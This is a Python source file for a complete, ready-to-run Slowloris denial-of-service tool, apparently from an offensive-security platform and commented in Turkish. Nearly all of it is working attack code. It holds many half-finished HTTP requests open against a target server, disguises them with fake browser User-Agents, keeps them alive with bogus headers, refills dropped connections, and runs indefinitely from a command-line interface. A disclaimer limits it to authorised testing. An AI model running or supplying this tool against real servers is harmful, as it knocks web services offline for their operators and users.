"""
╔══════════════════════════════════════════════════════════════════╗
║           SLOWLORIS  —  Slow HTTP DoS Module                     ║
║                                                                  ║
║   Part of the DoZER Offensive Security Platform                  ║
║   Developed by  Netlore Security  <netloresecurity.com>          ║
║   Author  : Netlore Security Research Team                       ║
║   Version : 2.0.0  (Python 3 rewrite)                           ║
║   License : MIT                                                  ║
╚══════════════════════════════════════════════════════════════════╝

YASAL UYARI
-----------
Bu araç yalnızca eğitim ve güvenlik araştırmaları amacıyla yazılmıştır.
Yalnızca kendi kontrolünüzdeki veya açık yazılı izin aldığınız sistemlerde
kullanınız. Yetkisiz sistemlere karşı kullanmak yasadışıdır.

Teknik Arka Plan
----------------
Slowloris, Apache gibi thread-per-connection modeliyle çalışan HTTP
sunucularını hedef alan bir Yavaş HTTP DoS (Denial of Service) saldırısıdır.

Saldırı prensibi:
  1. Sunucuya çok sayıda TCP bağlantısı açılır.
  2. Her bağlantıya yarım bırakılmış bir HTTP GET isteği gönderilir
     (bitiş işareti olan "\\r\\n\\r\\n" hiçbir zaman gönderilmez).
  3. Sunucu isteğin tamamlanmasını beklerken bağlantıyı canlı tutmak için
     periyodik olarak sahte HTTP başlık satırları gönderilir.
  4. Sunucunun thread havuzu dolduğunda yeni kullanıcı bağlantıları reddedilir.

Etkilenen sunucular:
  - Apache HTTP Server (mod_reqtimeout olmadan)
  - Benzer thread-per-connection modelindeki sunucular

Etkilenmeyenler:
  - Nginx, lighttpd, Node.js (event-loop tabanlı)
  - mod_reqtimeout etkin Apache

Kullanım
--------
  python slowloris.py <hedef_ip> [seçenekler]

  Örnek:
    python slowloris.py 192.168.1.10
    python slowloris.py 192.168.1.10 -p 8080 -s 500 -t 300 --verbose

Bağımlılıklar
-------------
  Standart kütüphane modülleri dışında harici bağımlılık yoktur.
  Python 3.7+ gereklidir.
"""

import socket
import random
import time
import sys
import logging
import argparse
from typing import List, Optional


# ---------------------------------------------------------------------------
# Logging yapılandırması
# ---------------------------------------------------------------------------

def _setup_logger(verbose: bool = False) -> logging.Logger:
    """Uygulama genelinde kullanılan logger'ı yapılandırır."""
    logger = logging.getLogger("slowloris")
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)

    handler = logging.StreamHandler(sys.stdout)
    handler.setLevel(logging.DEBUG if verbose else logging.INFO)

    fmt = logging.Formatter(
        fmt="[%(asctime)s] [%(levelname)-8s] %(message)s",
        datefmt="%H:%M:%S",
    )
    handler.setFormatter(fmt)
    logger.addHandler(handler)
    return logger


# ---------------------------------------------------------------------------
# Ana saldırı sınıfı
# ---------------------------------------------------------------------------

class Slowloris:
    """
    Slowloris HTTP Denial-of-Service aracı.

    Sunucuya çok sayıda yarım bırakılmış HTTP bağlantısı açarak sunucunun
    thread havuzunu tüketen saldırıyı gerçekleştirir.

    Parametreler
    ------------
    target_ip : str
        Hedef sunucunun IP adresi veya hostname.
    port : int
        Hedef HTTP port numarası (varsayılan: 80).
    socket_count : int
        Aynı anda açık tutulacak bağlantı sayısı (varsayılan: 200).
    verbose : bool
        Ayrıntılı log çıktısı etkinleştirme (varsayılan: False).
    """

    # Sahte User-Agent listesi - sunucuya gerçek tarayıcı gibi görünmek için
    _USER_AGENTS: List[str] = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 "
        "(KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    ]

    def __init__(
        self,
        target_ip: str,
        port: int = 80,
        socket_count: int = 200,
        verbose: bool = False,
    ) -> None:
        self._ip = target_ip
        self._port = port
        self._socket_count = socket_count
        self._sockets: List[socket.socket] = []
        self._logger = _setup_logger(verbose)

        self._logger.info(
            "Hedef: %s:%d | Bağlantı sayısı: %d", self._ip, self._port, socket_count
        )
        self._logger.info("Başlangıç bağlantıları oluşturuluyor...")
        self._sockets = self._create_socket_pool(socket_count)
        self._logger.info(
            "%d/%d bağlantı başarıyla kuruldu.", len(self._sockets), socket_count
        )

    # ------------------------------------------------------------------
    # Dahili yardımcılar
    # ------------------------------------------------------------------

    def _build_initial_request(self) -> bytes:
        """
        Sunucuya gönderilecek eksik HTTP GET isteğini oluşturur.

        Kasıtlı olarak bitiş dizisi (\\r\\n\\r\\n) eklenmez; böylece
        sunucu isteğin devamını beklemeye devam eder.
        """
        path = f"/?{random.randint(0, 9999)}"
        ua = random.choice(self._USER_AGENTS)
        request = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {self._ip}\r\n"
            f"User-Agent: {ua}\r\n"
            f"Accept-Language: en-US,en;q=0.9,tr;q=0.8\r\n"
            f"Accept-Encoding: gzip, deflate\r\n"
            f"Connection: keep-alive\r\n"
            # Bilerek bitirilmemiş istek — \r\n\r\n YOK
        )
        return request.encode("utf-8")

    def _build_keep_alive_header(self) -> bytes:
        """
        Bağlantıyı canlı tutmak için gönderilen sahte HTTP başlık satırı.

        X-a gibi özel başlıklar sunucu tarafından genellikle sessizce
        kabul edilir ve istek hâlâ tamamlanmamış sayılır.
        """
        return f"X-Keep-Alive: {random.randint(1, 5000)}\r\n".encode("utf-8")

    def _new_socket(self) -> Optional[socket.socket]:
        """
        Hedef sunucuya yeni bir TCP bağlantısı açar ve ilk HTTP GET
        isteğini gönderir.

        Bağlantı kurulamazsa en fazla `max_retries` kez yeniden dener;
        başarısız olursa None döner (özyineleme yerine döngü kullanılır).
        """
        max_retries = 5
        for attempt in range(1, max_retries + 1):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((self._ip, self._port))
                s.send(self._build_initial_request())
                self._logger.debug("Yeni soket açıldı (deneme %d)", attempt)
                return s
            except socket.error as exc:
                self._logger.debug(
                    "Soket hatası (deneme %d/%d): %s", attempt, max_retries, exc
                )
                time.sleep(0.5)
        self._logger.warning("Yeni soket açılamadı (%d denemeden sonra).", max_retries)
        return None

    def _create_socket_pool(self, count: int) -> List[socket.socket]:
        """Belirtilen sayıda soket oluşturur ve listeyi döner."""
        pool: List[socket.socket] = []
        for _ in range(count):
            s = self._new_socket()
            if s is not None:
                pool.append(s)
        return pool

    # ------------------------------------------------------------------
    # Genel API
    # ------------------------------------------------------------------

    def attack(self, timeout: float = float("inf"), sleep_interval: float = 15.0) -> None:
        """
        Slowloris saldırısını başlatır.

        Her `sleep_interval / bağlantı_sayısı` saniyede bir tüm açık
        bağlantılara keep-alive başlık satırı gönderilir. Kopan
        bağlantılar yenileriyle değiştirilir.

        Parametreler
        ------------
        timeout : float
            Saldırının kaç saniye süreceği (varsayılan: sonsuz).
        sleep_interval : float
            Her tam tur arasındaki bekleme süresi saniye cinsinden
            (varsayılan: 15 saniye).
        """
        start_time = time.time()
        sent_total = 0
        self._logger.info(
            "Saldırı başlıyor | Timeout: %s saniye | Tur aralığı: %.1f sn",
            "sonsuz" if timeout == float("inf") else str(int(timeout)),
            sleep_interval,
        )

        try:
            while (time.time() - start_time) < timeout:
                self._logger.info(
                    "Aktif bağlantı: %d | Gönderilen paket: %d",
                    len(self._sockets),
                    sent_total,
                )

                dead_sockets: List[socket.socket] = []

                for s in list(self._sockets):
                    try:
                        s.send(self._build_keep_alive_header())
                        sent_total += 1
                    except socket.error as exc:
                        self._logger.debug("Soket koptu: %s — yenileniyor.", exc)
                        dead_sockets.append(s)

                # Kopan soketleri temizle ve yenilerini ekle
                for dead in dead_sockets:
                    self._sockets.remove(dead)
                    replacement = self._new_socket()
                    if replacement is not None:
                        self._sockets.append(replacement)

                # Eksik soketleri tamamlamaya çalış
                shortfall = self._socket_count - len(self._sockets)
                if shortfall > 0:
                    self._logger.debug("%d eksik soket tamamlanıyor.", shortfall)
                    for _ in range(shortfall):
                        s = self._new_socket()
                        if s is not None:
                            self._sockets.append(s)

                # Her sokete eşit dağıtılmış bekleme
                per_socket_sleep = sleep_interval / max(len(self._sockets), 1)
                time.sleep(per_socket_sleep)

        except KeyboardInterrupt:
            self._logger.info("Kullanıcı tarafından durduruldu (Ctrl+C).")
        finally:
            self._cleanup()
            elapsed = time.time() - start_time
            self._logger.info(
                "Saldırı tamamlandı. Süre: %.1f sn | Toplam paket: %d",
                elapsed,
                sent_total,
            )

    def _cleanup(self) -> None:
        """Tüm açık soketleri kapatır."""
        self._logger.info("Bağlantılar kapatılıyor...")
        for s in self._sockets:
            try:
                s.close()
            except socket.error:
                pass
        self._sockets.clear()


# ---------------------------------------------------------------------------
# Komut satırı arayüzü
# ---------------------------------------------------------------------------

def _parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="slowloris",
        description=(
            "Slowloris HTTP DoS aracı — yalnızca eğitim ve yetkili pentest amaçlıdır."
        ),
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )

    parser.add_argument(
        "target",
        metavar="HEDEF_IP",
        help="Hedef sunucunun IP adresi veya hostname.",
    )
    parser.add_argument(
        "-p", "--port",
        type=int,
        default=80,
        metavar="PORT",
        help="Hedef HTTP port numarası.",
    )
    parser.add_argument(
        "-s", "--sockets",
        type=int,
        default=200,
        metavar="SAYI",
        dest="socket_count",
        help="Aynı anda açık tutulacak bağlantı sayısı.",
    )
    parser.add_argument(
        "-t", "--timeout",
        type=float,
        default=0,
        metavar="SANIYE",
        help="Saldırı süresi saniye cinsinden (0 = sonsuz).",
    )
    parser.add_argument(
        "-i", "--interval",
        type=float,
        default=15.0,
        metavar="SANIYE",
        dest="sleep_interval",
        help="Keep-alive tur aralığı (saniye).",
    )
    parser.add_argument(
        "-v", "--verbose",
        action="store_true",
        default=False,
        help="Ayrıntılı debug çıktısı etkinleştir.",
    )

    return parser.parse_args()


# ---------------------------------------------------------------------------
# Marka banner'ı
# ---------------------------------------------------------------------------

_BANNER = r"""
  ____  _               _            _     
 / ___|| | _____      _| | ___  _ __(_)___ 
 \___ \| |/ _ \ \ /\ / / |/ _ \| '__| / __|
  ___) | | (_) \ V  V /| | (_) | |  | \__ \
 |____/|_|\___/ \_/\_/ |_|\___/|_|  |_|___/

  [ Part of DoZER Offensive Security Platform ]
  [ Developed by Netlore Security             ]
  [ https://netloresecurity.com               ]
"""


def _print_banner() -> None:
    print(_BANNER)


# ---------------------------------------------------------------------------
# Giriş noktası
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    _print_banner()
    args = _parse_args()

    effective_timeout = float("inf") if args.timeout <= 0 else args.timeout

    attacker = Slowloris(
        target_ip=args.target,
        port=args.port,
        socket_count=args.socket_count,
        verbose=args.verbose,
    )
    attacker.attack(timeout=effective_timeout, sleep_interval=args.sleep_interval)
